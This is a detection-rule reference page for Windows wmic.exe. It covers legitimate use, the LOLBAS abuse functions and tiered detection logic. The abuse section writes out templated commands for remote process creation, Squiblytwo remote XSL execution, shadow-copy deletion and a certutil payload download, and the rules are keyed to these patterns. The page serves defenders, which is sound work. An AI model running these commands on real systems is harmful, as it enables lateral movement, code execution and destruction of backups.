# wmic.exe

**Binary:** `C:\Windows\System32\wbem\wmic.exe`
**BSM prefix:** W
**ATT&CK:** T1047, T1220, T1490

## Intended Purpose

Wmic.exe is the Windows Management Instrumentation Command-line interface. It provides a command-line entry point to WMI, which exposes system management data and operations across Windows components. Administrators use wmic to query system information (`wmic os get caption`), manage processes (`wmic process list`), configure services, and perform inventory tasks. Enterprise monitoring tools query WMI extensively for hardware and software inventory.

Wmic supports remote operations via the `/node:` parameter, enabling administrators to execute WMI queries and operations on remote systems within a domain. Output formatting uses XSL stylesheets via the `/format:` parameter, with a set of built-in standard stylesheets (csv, list, htable, hform, table, rawxml, texttable).

Note: Microsoft deprecated wmic.exe beginning in Windows 11. The PowerShell `Get-CimInstance` and `Get-WmiObject` cmdlets provide equivalent functionality.

*Reference: [Microsoft Docs — wmic](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/wmic)*

## Abuse Surface

The LOLBAS project documents multiple abuse functions for wmic.exe:

1. **Remote process creation** — `wmic /node:{TARGET} process call create "cmd.exe /c {PAYLOAD}"`. Creates a process on a remote system via WMI. The primary lateral movement abuse vector. T1047.

2. **XSL Script Processing (Squiblytwo)** — `wmic os get /format:"{URL}.xsl"`. Loads and executes a remote XSL stylesheet containing embedded JScript or VBScript. The XSL transform executes arbitrary code. T1220.

3. **Shadow copy deletion** — `wmic shadowcopy delete`. Deletes Volume Shadow Copies, a standard precursor to data destruction. T1490.

4. **LOLBin-targeted process creation** — `wmic process call create "certutil -urlcache -f {URL} payload.exe"`. Creates a LOLBin process via WMI, using wmic as the orchestrator. T1047.

*Reference: [LOLBAS — Wmic](https://lolbas-project.github.io/lolbas/Binaries/Wmic/), [ATT&CK T1047](https://attack.mitre.org/techniques/T1047/)*

## Behavioral Contrast

Legitimate wmic use is predominantly read-only queries: system inventory, process listing, service status. These operations do not create processes, do not delete shadow copies, and use only standard output format stylesheets. When remote operations are used legitimately, they typically query information rather than create processes.

The divergences that separate abuse from legitimate use:

- **`process call create` subcommand.** Legitimate administrative use of wmic rarely creates processes via WMI — administrators typically invoke processes directly. The `process call create` subcommand is the core of WMI-based execution and lateral movement.
- **Non-standard XSL stylesheet.** The `/format:` parameter with a value outside the built-in set (csv, list, htable, hform, table, rawxml, texttable) or outside the `wbem` directory indicates an attacker-supplied XSL file. The Squiblytwo technique uses this to execute arbitrary code through an XSL transform.
- **Shadow copy deletion.** Deleting shadow copies is a destructive preparation action. Legitimate administrative workflows rarely delete all shadow copies.
- **Remote `/node:` with process creation.** Combining remote targeting with process creation is the lateral-movement execution pattern.

## BSM Detections

### BN — Benign

**W-BN1** — Standard WMI query. No process-creation subcommand, no non-standard XSL, no shadow copy deletion, no remote node targeting. The wmic instance performed read-only or standard management operations.

### SUS — Suspicious

**W-SUS1** — `process call create` subcommand present (`CmdHasProcessCreate`). Wmic is being used to create a process via WMI. This is the single most significant wmic abuse indicator. Alone it is SUS because rare legitimate scripts do use WMI process creation for automation.

**W-SUS2** — Remote `/node:` parameter present (`CmdHasRemoteNode`). Wmic is targeting a remote system. Remote WMI queries are legitimate for inventory and monitoring. Suspicious alone; convergence with process creation escalates to OOB.

**W-SUS3** — Shadow copy delete command present (`CmdHasShadowDelete`). The command line contains `shadowcopy` and `delete`. Shadow copy management has narrow legitimate use. Suspicious alone; convergence with defense policy modification escalates to OOB.

### OOB — OutOfBound

**W-OOB1** — Non-standard XSL stylesheet (`CmdHasNonStdXsl`). The `/format:` parameter specifies an XSL file that is not one of the built-in standard formats (csv, list, htable, hform, table, rawxml, texttable) and is not located in the wbem system directory. This is the Squiblytwo technique (T1220) — the XSL file contains embedded script code that executes during the transform. Zero-FP signal for wmic.

**W-OOB2** — Remote node AND process creation. Convergence of W-SUS2 and W-SUS1 (`CmdHasRemoteNode` AND `CmdHasProcessCreate`). Wmic is creating a process on a remote system. This is the WMI lateral movement pattern — the attacker uses WMI to execute code on a target machine.

**W-OOB3** — Process creation targeting a LOLBin (`CmdHasProcessCreate` AND `CmdHasLolbinPayload`). The `process call create` argument specifies one of the 34 monitored LOLBins as the target executable. The created process is itself a LOLBin, indicating a chain of LOLBin-to-LOLBin execution via WMI.

**W-OOB4** — Shadow copy deletion AND defense policy modification (`CmdHasShadowDelete` AND `HasDefensePolicyWrite`). Shadow copies are being deleted concurrently with defense-policy registry modifications. The combination of data-destruction preparation with defense impairment is characteristic of pre-encryption activity. Neither signal alone is sufficient; their convergence confirms coordinated destructive preparation.

### CAC — ConfirmedAttackChain

**W-CAC1** — Process creation AND LOLBin child spawned (`CmdHasProcessCreate` AND `HasLolbinChild`). The wmic `process call create` command was issued and a monitored LOLBin child was subsequently observed in the process tree. The WMI-launched process created further LOLBin activity, confirming a multi-stage execution chain with wmic as the orchestrator.
